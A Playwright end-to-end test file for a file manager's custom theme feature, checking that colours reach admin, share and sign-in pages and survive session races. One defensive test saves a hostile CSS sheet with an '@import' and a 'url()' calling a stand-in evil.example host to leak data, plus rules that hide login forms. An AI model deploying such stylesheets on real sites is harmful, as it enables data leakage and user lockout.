/**
 * tema:v1 — an operator makes filex look like their own product.
 *
 * The unit tests pin the pieces: the derivations, the validator, the tenant
 * refusal, the palette registry. What only a browser can answer is whether the
 * pieces meet — whether a theme composed on one screen is actually painting a
 * different screen, and whether a stranger with no account sees it too.
 *
 * Two walks:
 *
 *  1. COMPOSE → APPLY → SEE IT SOMEWHERE ELSE → SEE IT ON A PUBLIC LINK.
 *     The tokens are read back with `getComputedStyle`, not by looking at
 *     screenshots: a palette that is registered but never painted computes to
 *     the stock value and looks completely normal, which is exactly how the
 *     sign-in page went unthemed until it was measured here.
 *
 *  2. THE ESCAPE HATCH CANNOT LOCK ANYBODY OUT. A deliberately hostile sheet
 *     is saved, and the two surfaces that must survive it are measured: the
 *     sign-in page (which never receives it) and the admin screen that removes
 *     it (which suspends it, and is carved out of its scope besides).
 */
import { test, expect, type Page } from '@playwright/test';
import { loginAs, dismissInstallBanner, logout } from '../helpers/auth';
import { underBase } from '../helpers/base';
import { dropStorageByName, newAuthedRequest, seedLocalStorage } from '../helpers/seed';
import { WEB_PREFS_URL, readWebPrefs, restoreWebPrefs } from '../helpers/prefs';

// This file waits for a quiet network. The panel's service worker fetches its
// whole precache (some 500 files) behind the first page, and on a loaded
// machine that alone outlasts the wait (202 in Chromium, 2026-12-29).
test.use({ serviceWorkers: 'block' });

const STORAGE = `e2e-theme98-${Date.now()}`;
const MOUNT = `/tmp/filex-${STORAGE}`;
const FILE_NAME = 'rapor.txt';

const THEME_KEY = 'e2e-acme';
const THEME_ID = `custom:${THEME_KEY}`;
/** Nothing in the stock palette is near this, so a match cannot be a coincidence. */
const BRAND = '#7a1f5c';
const BRAND_BG = '#fffaf7';
const BRAND_RADIUS = '14px';

/** Read a `--fe-*` token as the browser actually resolves it. */
function token(page: Page, name: string) {
  return page.evaluate(
    (n) => getComputedStyle(document.documentElement).getPropertyValue(n).trim(),
    name,
  );
}

test.describe('tema:v1 — a custom theme, composed and worn', () => {
  /* ⚠ The account's web preferences as this spec found them. Choosing a
     palette while signed in writes it into the shared admin's preference
     document, which outranks the browser's own choice: the "signing out"
     case leaves "night" there, and the next engine's run of this spec on
     the same server painted night over the theme it had just applied
     (0.50 test phase: Chromium green, then Firefox and WebKit red; either
     engine alone on a fresh server green). Put back as found. */
  let prefsBefore: Record<string, unknown> = {};

  /* ⚠ SERIAL, because it is: every case after the first wears the theme the
     first one composes, and nothing else creates it. Left parallel-in-name,
     one red tore the worker down, afterAll deleted the theme, and every later
     case - and the red one's own retry - measured a theme that no longer
     existed: the 0.57 second full chain read as five reds on WebKit
     (112, 131, 226, 284, 318), and it was one (DELETE e2e-acme 200 right
     after 112's first attempt, 404 after every later one). Serial, a red
     stops the walk and the retry walks it again from the compose. */
  test.describe.configure({ mode: 'serial' });

  test.beforeAll(async ({ playwright, baseURL, request }) => {
    const api = await newAuthedRequest(playwright, baseURL ?? '');
    prefsBefore = await readWebPrefs(api);
    await api.dispose();
    await dropStorageByName(request, STORAGE);
    await seedLocalStorage(request, STORAGE, MOUNT);
  });

  test.afterAll(async ({ playwright, baseURL, request }) => {
    const api = await newAuthedRequest(playwright, baseURL ?? '');
    await restoreWebPrefs(api, prefsBefore).catch(() => undefined);
    await api.delete(`/api/admin/themes/${THEME_KEY}`);
    await api.patch('/api/admin/settings', {
      data: { 'ui.default_theme': 'default', 'ui.custom_css': '', 'ui.custom_css_enabled': 'false' },
    });
    await api.dispose();
    await dropStorageByName(request, STORAGE);
  });

  test('compose it in the admin panel, and it appears beside the built-in palettes', async ({
    page,
  }) => {
    await dismissInstallBanner(page);
    await loginAs(page);
    await page.goto('/admin/appearance');

    await expect(page.getByTestId('appearance-page')).toBeVisible();

    await page.getByTestId('theme-name').locator('input').fill('Acme Bulut');
    // The key is suggested from the name; type our own so the cleanup knows it.
    await page.getByTestId('theme-key').locator('input').fill(THEME_KEY);
    await page.getByTestId('tokhex---fe-primary').fill(BRAND);
    await page.getByTestId('tokhex---fe-bg').fill(BRAND_BG);
    await page.getByTestId('theme-radius').locator('input').fill('14');

    // The preview is painted by the draft, not by a mock-up.
    await expect(page.getByTestId('theme-preview')).toHaveAttribute(
      'style',
      new RegExp(`--fe-primary:\\s*${BRAND}`),
    );

    await page.getByTestId('theme-save').click();

    // It is stored, prefixed, and on the PUBLIC palette payload.
    await expect
      .poll(async () => {
        const res = await page.request.get('/api/appearance');
        const body = await res.json();
        return (body.themes ?? []).map((t: { id: string }) => t.id);
      })
      .toContain(THEME_ID);

    await expect(page.getByText(THEME_ID)).toBeVisible();
  });

  test('applying it paints a DIFFERENT page, not just the editor', async ({ page }) => {
    await dismissInstallBanner(page);
    await loginAs(page);

    // Choose it the way a person does — the palette id this browser remembers.
    await page.addInitScript((id) => localStorage.setItem('filex.palette', id), THEME_ID);

    await page.goto('/admin/explore');
    // ⚠ Measured, not eyeballed. A palette that is registered but never
    // painted resolves to the stock value and looks entirely normal.
    await expect.poll(() => token(page, '--fe-primary')).toBe(BRAND);
    expect(await token(page, '--fe-bg')).toBe(BRAND_BG);
    expect(await token(page, '--fe-radius')).toBe(BRAND_RADIUS);

    // A second, unrelated admin page wears it too.
    await page.goto('/admin/users');
    await expect.poll(() => token(page, '--fe-primary')).toBe(BRAND);
  });

  /* ⚠⚠ The case above, with the timing it lost on: the 0.57 second full chain
     (WebKit) left /admin/explore 180 ms after it loaded, while Explore.vue's
     own `GET /api/auth/me` was still on its way back. WebKit and Firefox run
     a page's error handlers while the next page loads; the dropped request
     was taken for "signed out", and the page that was being left cleared
     `filex.session` and the person's palette from this browser's storage.
     /admin/users then booted as a signed-out window and, the account holding
     no palette, never got the person's back: stock blue, the whole time.
     (Chromium does not run them, which is why only WebKit was red.)

     Here the question is HELD until the page is left, so the race is lost
     every time: once after the page has learned who is signed in (the
     chain's case), once before it has learned anything (a cold load left
     early). The account is given no palette, as it had none in the chain:
     the person's choice is the one this browser remembers. */
  for (const variant of [
    { name: 'after the page has learned who is signed in', answerFirst: true },
    { name: 'before it has learned anything', answerFirst: false },
  ]) {
    test(`a page left while it asks who is signed in does not sign the browser out - ${variant.name}`, async ({
      page,
    }) => {
      await dismissInstallBanner(page);
      await loginAs(page);
      const doc = await readWebPrefs(page.request);
      delete doc.palette;
      const put = await page.request.put(WEB_PREFS_URL, { data: { prefs: doc } });
      expect(put.ok(), `prefs PUT failed: ${put.status()}`).toBe(true);

      await page.addInitScript((id) => {
        localStorage.setItem('filex.palette', id);
        (window as unknown as { __bootSession: string | null }).__bootSession =
          localStorage.getItem('filex.session');
      }, THEME_ID);

      // ⚠ The page the sign-in landed on (/admin/home) asks its first questions
      // - /api/auth/me among them - for a moment after it is drawn. On WebKit a
      // request of that page caught by the route below and answered after the
      // goto began left the navigation unsent: the goto timed out at 15 s with
      // nothing reaching the server (0.61.0 gate, webkit 4/4, twice). Let it
      // finish first, so the route sees only the page this test opens.
      await page.waitForLoadState('networkidle');

      let holding = true;
      let answered = !variant.answerFirst;
      const held: Array<() => void> = [];
      await page.route('**/api/auth/me', async (route) => {
        if (!holding) return route.continue();
        if (!answered) {
          answered = true;
          return route.continue();
        }
        await new Promise<void>((resolve) => held.push(resolve));
        await route.continue().catch(() => undefined);
      });
      page.on('request', (r) => {
        if (r.isNavigationRequest() && new URL(r.url()).pathname.endsWith('/admin/users')) holding = false;
      });

      // ⚠ Not to `load`: with the very first question held (the cold case),
      // WebKit's goto never reached `load` in 15 s (measured; Firefox did).
      await page.goto('/admin/explore', { waitUntil: 'domcontentloaded' });
      await expect.poll(() => token(page, '--fe-primary')).toBe(BRAND);
      await expect.poll(() => held.length, 'a question is on its way when the page is left').toBeGreaterThan(0);

      await page.goto('/admin/users');
      for (const release of held.splice(0)) release();

      await expect.poll(() => token(page, '--fe-primary'), 'the next page wears the person\'s palette').toBe(BRAND);
      expect(
        await page.evaluate(() => (window as unknown as { __bootSession: string | null }).__bootSession),
        'the page that was left must not have signed this browser out',
      ).toBe('1');
      await page.unroute('**/api/auth/me');
    });
  }

  /* ⚠⚠ And a server that was reached but could not answer: a proxy's 502
     while filex restarts. Only 401 and 403 mean "nobody" (stores/auth
     meFailure); a 502 used to null the user like a 401, and the page forgot
     the session hint and the person's palette on the spot (warm: the page
     already knew who was signed in) or sent a live session to the sign-in
     page (cold). Warm: one 502, on a question asked once an answer is in.
     Cold: the server answers the first TWO questions with a 502, the way a
     restart answers every question for a moment - the panel asks more than
     once as it boots (the router guard, App.vue), and with one 502 which
     question got it, and which answer landed first, decided the run (green on
     Chromium and Firefox, red on WebKit, before the fix). Then the real answer:
     the page stays where it is, wears the person's palette, and never
     removes `filex.session`. */
  for (const variant of [
    { name: 'its first questions, on a cold load', path: '/admin/users', ready: 'account-menu', fail: 2, failAfterAnswer: false },
    {
      name: 'a later question, once the page knows who is signed in',
      path: '/admin/explore',
      ready: '',
      fail: 1,
      failAfterAnswer: true,
    },
  ]) {
    test(`a 502 from the server, asked who is signed in, signs nobody out - ${variant.name}`, async ({ page }) => {
      await dismissInstallBanner(page);
      await loginAs(page);
      const doc = await readWebPrefs(page.request);
      delete doc.palette;
      const put = await page.request.put(WEB_PREFS_URL, { data: { prefs: doc } });
      expect(put.ok(), `prefs PUT failed: ${put.status()}`).toBe(true);

      await page.addInitScript((id) => {
        localStorage.setItem('filex.palette', id);
        const w = window as unknown as { __removed: string[] };
        w.__removed = [];
        const removeItem = Storage.prototype.removeItem;
        Storage.prototype.removeItem = function (key: string) {
          w.__removed.push(key);
          return removeItem.call(this, key);
        };
      }, THEME_ID);

      // ⚠ The page the sign-in landed on (/admin/home) asks its first questions
      // - /api/auth/me among them - for a moment after it is drawn. On WebKit a
      // request of that page caught by the route below and answered after the
      // goto began left the navigation unsent: the goto timed out at 15 s with
      // nothing reaching the server (0.61.0 gate, webkit 4/4, twice). Let it
      // finish first, so the route sees only the page this test opens.
      await page.waitForLoadState('networkidle');

      let answered = false;
      let failed = 0;
      let answeredAfter = 0;
      await page.route('**/api/auth/me', async (route) => {
        if (failed < variant.fail && (!variant.failAfterAnswer || answered)) {
          failed++;
          return route.fulfill({ status: 502, contentType: 'text/html', body: '<html><body>502 Bad Gateway</body></html>' });
        }
        const res = await route.fetch();
        await route.fulfill({ response: res });
        answered = true;
        if (failed === variant.fail) answeredAfter++;
      });

      await page.goto(variant.path);
      await expect.poll(() => failed, 'the 502s were served').toBe(variant.fail);
      await expect(page).toHaveURL(new RegExp(`${variant.path}$`));
      // Signed-in content: the panel's account menu, or the explorer's storage.
      const signedIn = variant.ready ? page.getByTestId(variant.ready) : page.getByText(STORAGE).first();
      await expect(signedIn).toBeVisible({ timeout: 20_000 });
      await expect.poll(() => token(page, '--fe-primary'), 'the person\'s palette is still on').toBe(BRAND);
      // A moment for anything the answers set off, then the evidence.
      await page.waitForTimeout(1000);
      expect(await token(page, '--fe-primary')).toBe(BRAND);
      expect(await page.evaluate(() => localStorage.getItem('filex.session'))).toBe('1');
      expect(
        await page.evaluate(() => (window as unknown as { __removed: string[] }).__removed),
        'nothing forgot the session',
      ).not.toContain('filex.session');
      // ⚠ And the panel asked again (stores/auth askWho), and got its answer.
      await expect.poll(() => answeredAfter, 'asked again after the 502').toBeGreaterThan(0);
      await page.unroute('**/api/auth/me');
    });
  }

  test('made the instance default, it reaches a page with no account at all', async ({
    page,
    playwright,
    baseURL,
    browser,
  }) => {
    const api = await newAuthedRequest(playwright, baseURL ?? '');
    await api.patch('/api/admin/settings', { data: { 'ui.default_theme': THEME_ID } });

    // A PIN-gated share renders a server-side page, which is the surface a
    // stranger actually lands on.
    const up = await api.post('/api/files/manager?action=upload', {
      multipart: {
        path: `${STORAGE}://`,
        file: { name: FILE_NAME, mimeType: 'text/plain', buffer: Buffer.from('theme bytes') },
      },
    });
    expect(up.ok()).toBeTruthy();

    const shareRes = await api.post('/api/files/share', {
      data: { path: `${STORAGE}://${FILE_NAME}`, kind: 'file', pin: '4821' },
    });
    expect(shareRes.ok()).toBeTruthy();
    const shareURL: string = (await shareRes.json()).share.url;
    await api.dispose();

    // ⚠⚠ A BRAND-NEW CONTEXT: no cookies, no localStorage, nobody's account.
    // An anonymous visitor's page may not depend on anybody's preferences, so
    // this is the only honest way to measure it.
    const anon = await browser.newContext();
    const anonPage = await anon.newPage();

    // ── the page a JavaScript browser gets ──────────────────────────────
    //
    // ⚠⚠ THE SURFACE MOVED UNDER THIS TEST. A `/s/` link used to be HTML that
    // Go wrote by hand, wearing the `--px-*` vocabulary of
    // `handlers/share.go`'s `publicPageStyle`; since "a public door that is
    // actually closed" (feat/app-plugins) a JavaScript browser is answered
    // with the SPA shell instead (`routes.go` → `wantsPublicShell`), and the
    // PIN gate it draws is `packages/core`'s `PublicPinGate.vue`, which speaks
    // `--fe-*` like the rest of the product. Measured 2026-09-21: the theme
    // was correctly on this page all along (`--fe-primary` = the brand, and
    // `<style data-filex-theme>` present), and it was the ASSERTION that was
    // reading a token this surface no longer has — `--px-accent` came back
    // `""`, not the stock blue, because it is not declared here at all.
    //
    // ⚠ The token names changed; the QUESTION did not. Both readers still
    // exist, so both are measured.
    await anonPage.goto(shareURL);
    await expect(anonPage.getByTestId('public-page-pin')).toBeVisible();

    await expect.poll(() => token(anonPage, '--fe-primary')).toBe(BRAND);
    expect(await token(anonPage, '--fe-bg'), 'the PIN page must follow the instance theme').toBe(
      BRAND_BG,
    );

    // And the operator's colour is really on the button a stranger presses.
    const btnBg = await anonPage.evaluate(() => {
      const b = document.querySelector('[data-testid="public-page-pin-submit"]');
      return b ? getComputedStyle(b).backgroundColor : '';
    });
    expect(btnBg, 'the submit button wears the instance primary').toBe('rgb(122, 31, 92)');

    // #74 - and the page itself: its card and ground. This theme defines no
    // page of its own, so they come in its own tones - the card is its
    // surface, `--fe-bg`. They were stock white and grey under the brand.
    const cardBg = await anonPage.evaluate(() => {
      const c = document.querySelector('.fe-ppage__card');
      return c ? getComputedStyle(c).backgroundColor : '';
    });
    expect(cardBg, 'the share page card wears the theme, not the stock white').toBe('rgb(255, 250, 247)');

    // ── and the page a browser with no JavaScript gets ──────────────────
    //
    // ⚠ Still served, still themed, and it is the reader the `--px-*` set was
    // written for: `?nojs` is the shell's own escape hatch
    // (`handlers/public_shell.go` → publicShellQueryEscapes), so this is the
    // Go PIN form with `publicThemeCSS` on it. Dropping this half when the SPA
    // arrived would have left the fallback free to lose the theme with nothing
    // to notice.
    const nojs = await anon.newPage();
    await nojs.goto(`${shareURL}${shareURL.includes('?') ? '&' : '?'}nojs=1`);
    const accent = await nojs.evaluate(() =>
      getComputedStyle(document.documentElement).getPropertyValue('--px-accent').trim(),
    );
    expect(accent, 'the no-JS PIN page must follow the instance theme too').toBe(BRAND);
    const nojsBtn = await nojs.evaluate(() => {
      const b = document.querySelector('.btn');
      return b ? getComputedStyle(b).backgroundColor : '';
    });
    expect(nojsBtn).toBe('rgb(122, 31, 92)');

    await anon.close();
  });

  test('signed out, the page wears the INSTANCE — not the last person at this browser', async ({
    browser,
    playwright,
    baseURL,
  }) => {
    // ⚠⚠ The owner's rule, 2026-09-21: "logoutluyken zaten seçtiğim tema
    // değil, şirketin default, yoksa filex'in default teması gelecek;
    // tarayıcı gece modundaysa gece modunda olacak ya da light mode."
    const api = await newAuthedRequest(playwright, baseURL ?? '');
    await api.patch('/api/admin/settings', { data: { 'ui.default_theme': THEME_ID } });
    await api.dispose();

    // A browser somebody used and walked away from WITHOUT signing out — an
    // expired cookie, a closed tab, the next person sitting down. The stale
    // session hint is the whole point: with it the old code read their palette
    // at module load AND `hasOwnChoice()` stood the operator's own default
    // down, so the brand never reached the one page every customer sees first.
    const ctx = await browser.newContext();
    const page = await ctx.newPage();
    await page.addInitScript(() => {
      localStorage.setItem('filex.palette', 'night');
      localStorage.setItem('filex.thememode', 'dark');
      localStorage.setItem('filex.theme', 'dark');
      localStorage.setItem('filex.session', '1');
    });

    await page.goto('/admin/login');
    await expect(page.locator('input[type="password"]')).toBeVisible();

    // ⚠ POLLED, and the poll is not decoration: a forged hint is believed for
    // exactly as long as `/api/auth/me` takes to contradict it. That round
    // trip is the entire remaining window, and after a real sign-out there is
    // none at all because the hint is already gone.
    await expect.poll(() => token(page, '--fe-primary')).toBe(BRAND);
    expect(await token(page, '--fe-bg')).toBe(BRAND_BG);

    // ⚠ And the BROWSER decides light or dark. This context is light, so a
    // `filex.theme` of `dark` left behind by the previous person must not
    // darken the sign-in page.
    await expect
      .poll(() => page.evaluate(() => document.documentElement.classList.contains('dark')))
      .toBe(false);

    // ⚠ The keys are not merely unread, they are gone — owner: "oturum
    // kapanınca temizlersek localstorage'ı tamamız ya o kısımda". (The init
    // script writes them again on the NEXT navigation; this measures the load
    // they were cleared on.)
    await expect.poll(() => page.evaluate(() => localStorage.getItem('filex.palette'))).toBeNull();
    expect(await page.evaluate(() => localStorage.getItem('filex.theme'))).toBeNull();
    expect(await page.evaluate(() => localStorage.getItem('filex.session'))).toBeNull();

    // ⚠ …but the PUBLIC fact survives, or the sign-in page goes back to
    // flashing stock blue on its first frame for everybody.
    expect(await page.evaluate(() => localStorage.getItem('filex.instancetheme'))).not.toBeNull();

    await ctx.close();
  });

  test('signing out hands the browser back to the instance', async ({ page }) => {
    await dismissInstallBanner(page);
    await loginAs(page);

    // Signed in and wearing a palette of their own - chosen on the ACCOUNT,
    // where the settings dialog puts it. ⚠ `filex.palette` is only the
    // first-paint mirror of the account's web preferences, and the account's
    // own palette paints over it once the document lands. Written to the
    // mirror alone, this case measured whatever the account held: after
    // "applying it" above that was `custom:e2e-acme` (the page wrote the
    // palette it was opened with into an account that had none), so the
    // brand came back instead of night (0.52.0 release round: 98 alone and
    // the LDAP subset red on all three engines, the account's document
    // saying `{"palette":"custom:e2e-acme"}`). afterAll puts the document
    // back as this spec found it.
    const doc = await readWebPrefs(page.request);
    const put = await page.request.put(WEB_PREFS_URL, { data: { prefs: { ...doc, palette: 'night' } } });
    expect(put.ok(), `prefs PUT failed: ${put.status()}`).toBe(true);
    await page.goto('/admin/explore');
    await expect.poll(() => token(page, '--fe-primary')).toBe('#2c4a9e');

    await logout(page);

    // ⚠ Through the real control (TopNav → `auth.logout()`), not by clearing
    // cookies: this is the wiring no unit test can reach.
    await expect.poll(() => token(page, '--fe-primary')).toBe(BRAND);
    expect(await page.evaluate(() => localStorage.getItem('filex.palette'))).toBeNull();
    expect(await page.evaluate(() => localStorage.getItem('filex.session'))).toBeNull();
  });

  // #74 - the owner, 2026-10-01: an operator's theme may define the share
  // page and the sign-in page itself; when it does, those pages wear exactly
  // that. (The theme above defines neither and its pages come in its own
  // tones - measured in the instance-default test.)
  test('a theme that defines its own share and sign-in pages gets exactly those', async ({
    playwright,
    baseURL,
    browser,
  }) => {
    const PAGES_KEY = 'e2e-acme-pages';
    const SHARE_CARD = '#fbf3ee';
    const SHARE_GROUND = '#efe2d9';
    const SIGNIN_CARD = '#fffdf9';
    const api = await newAuthedRequest(playwright, baseURL ?? '');
    try {
      const list = await (await api.get('/api/admin/themes')).json();
      const base = (list.themes ?? []).find((t: { key: string }) => t.key === THEME_KEY);
      expect(base, 'the composed theme is there to start from').toBeTruthy();
      const put = await api.put(`/api/admin/themes/${PAGES_KEY}`, {
        data: {
          ...base,
          key: PAGES_KEY,
          name: 'Acme Sayfalar',
          light: {
            ...base.light,
            '--fe-ppage-ground-1': SHARE_GROUND,
            '--fe-ppage-card': SHARE_CARD,
            '--fe-login-card': SIGNIN_CARD,
          },
        },
      });
      expect(put.ok(), `the server takes a theme's own pages: ${put.status()} ${await put.text()}`).toBe(true);
      await api.patch('/api/admin/settings', { data: { 'ui.default_theme': `custom:${PAGES_KEY}` } });

      const shareRes = await api.post('/api/files/share', {
        data: { path: `${STORAGE}://${FILE_NAME}`, kind: 'file' },
      });
      expect(shareRes.ok()).toBeTruthy();
      const shareURL: string = (await shareRes.json()).share.url;

      const anon = await browser.newContext();
      const page = await anon.newPage();
      await page.goto(shareURL);
      await expect(page.getByTestId('public-page')).toBeVisible();
      const share = await page.evaluate(() => {
        const card = document.querySelector('.fe-ppage__card');
        const root = document.querySelector('.fe.fe-ppage');
        return {
          card: card ? getComputedStyle(card).backgroundColor : '',
          ground: root ? getComputedStyle(root).getPropertyValue('--fe-ppage-ground-1').trim() : '',
        };
      });
      expect(share.card, 'the share page card is the theme\'s own').toBe('rgb(251, 243, 238)');
      expect(share.ground, 'and so is its ground').toBe(SHARE_GROUND);

      await page.goto('/admin/login');
      await expect(page.locator('input[type="password"]')).toBeVisible();
      await expect
        .poll(() =>
          page.evaluate(() => {
            const c = document.querySelector('.lg-card');
            return c ? getComputedStyle(c).backgroundColor : '';
          }),
        )
        .toBe('rgb(255, 253, 249)');
      await anon.close();
    } finally {
      await api.patch('/api/admin/settings', { data: { 'ui.default_theme': THEME_ID } });
      await api.delete(`/api/admin/themes/${PAGES_KEY}`);
      await api.dispose();
    }
  });
});

test.describe('tema:v1 — the escape hatch cannot lock anybody out', () => {
  // A sheet that tries every trick this feature has to survive: hide the
  // immune screen, blank the sign-in form, phone home, pull in a remote sheet.
  const HOSTILE = [
    '@import url("https://evil.example/x.css");',
    '.fe-css-immune, .fe-css-immune * { display: none !important; }',
    '.fe-list__row { background: url(https://evil.example/leak?row); }',
    'form, input, button { display: none !important; }',
    'body { outline: 3px solid #ff00ff; }',
  ].join('\n');

  test.beforeAll(async ({ playwright, baseURL }) => {
    const api = await newAuthedRequest(playwright, baseURL ?? '');
    await api.patch('/api/admin/settings', {
      data: { 'ui.custom_css': HOSTILE, 'ui.custom_css_enabled': 'true' },
    });
    await api.dispose();
  });

  test.afterAll(async ({ playwright, baseURL }) => {
    const api = await newAuthedRequest(playwright, baseURL ?? '');
    await api.patch('/api/admin/settings', {
      data: { 'ui.custom_css': '', 'ui.custom_css_enabled': 'false' },
    });
    await api.dispose();
  });

  test('what is served has been stripped of every way to reach the network', async ({
    playwright,
    baseURL,
  }) => {
    const api = await newAuthedRequest(playwright, baseURL ?? '');
    const body = await (await api.get('/api/me/custom-css')).json();
    await api.dispose();

    expect(body.enabled).toBe(true);
    expect(body.css).not.toContain('@import');
    expect(body.css).not.toContain('evil.example');
    expect(body.css).toContain('url("data:,")');
    expect(body.css).toContain('@scope (:root) to (.fe-css-immune)');
  });

  test('the sign-in page never receives it, but still wears the THEME', async ({ browser }) => {
    const anon = await browser.newContext();
    const page = await anon.newPage();

    // Anonymous: the endpoint that carries the sheet is behind auth.
    const res = await page.request.get('/api/me/custom-css');
    expect(res.status(), 'an anonymous visitor may not even download it').toBe(401);

    await page.goto('/admin/login');
    await expect(page.locator('input[type="password"]')).toBeVisible();
    expect(
      await page.evaluate(() => !!document.head.querySelector('style[data-filex-custom]')),
      'the sign-in page must not wear the operator stylesheet',
    ).toBe(false);
    // …and the hostile rule therefore did not apply.
    const outline = await page.evaluate(() => getComputedStyle(document.body).outlineColor);
    expect(outline).not.toBe('rgb(255, 0, 255)');

    // The public branding payload the login page DOES fetch carries no sheet.
    const branding = await (await page.request.get('/api/branding')).json();
    expect(Object.keys(branding)).not.toContain('custom_css');

    await anon.close();
  });

  test('the screen that removes it is reachable and usable while it is live', async ({ page }) => {
    await dismissInstallBanner(page);
    await loginAs(page);

    // First prove the sheet really is live somewhere else, or this test could
    // pass against a feature that simply never applied.
    await page.goto('/admin/explore');
    await expect
      .poll(() => page.evaluate(() => getComputedStyle(document.body).outlineColor))
      .toBe('rgb(255, 0, 255)');

    await page.goto('/admin/appearance');

    // GUARD A — the route takes the sheet out of the document entirely. This
    // is the one that survives `:root { display: none }`, which no amount of
    // scoping can undo.
    await expect
      .poll(() => page.evaluate(() => !!document.head.querySelector('style[data-filex-custom]')))
      .toBe(false);

    await expect(page.getByTestId('appearance-page')).toBeVisible();
    await expect(page.getByTestId('custom-css-remove')).toBeVisible();

    // GUARD B — even with guard A defeated, the @scope donut hole keeps the
    // panel out of the sheet's reach. Force the served sheet in and measure.
    await page.evaluate(async (url) => {
      const { css } = await (await fetch(url, { credentials: 'include' })).json();
      const el = document.createElement('style');
      el.setAttribute('data-guard-b-probe', '');
      el.textContent = css;
      document.head.appendChild(el);
    }, underBase('/api/me/custom-css'));

    // The sheet is demonstrably active on this very document…
    expect(await page.evaluate(() => getComputedStyle(document.body).outlineColor)).toBe(
      'rgb(255, 0, 255)',
    );
    // …and the immune panel is untouched by it.
    await expect(page.getByTestId('appearance-page')).toBeVisible();
    await expect(page.getByTestId('custom-css-remove')).toBeVisible();

    await page.evaluate(() =>
      document.head.querySelector('style[data-guard-b-probe]')?.remove(),
    );

    // And one click turns it off for good.
    page.once('dialog', (d) => d.accept());
    await page.getByTestId('custom-css-remove').click();

    await expect
      .poll(async () => (await (await page.request.get('/api/me/custom-css')).json()).enabled)
      .toBe(false);
  });
});
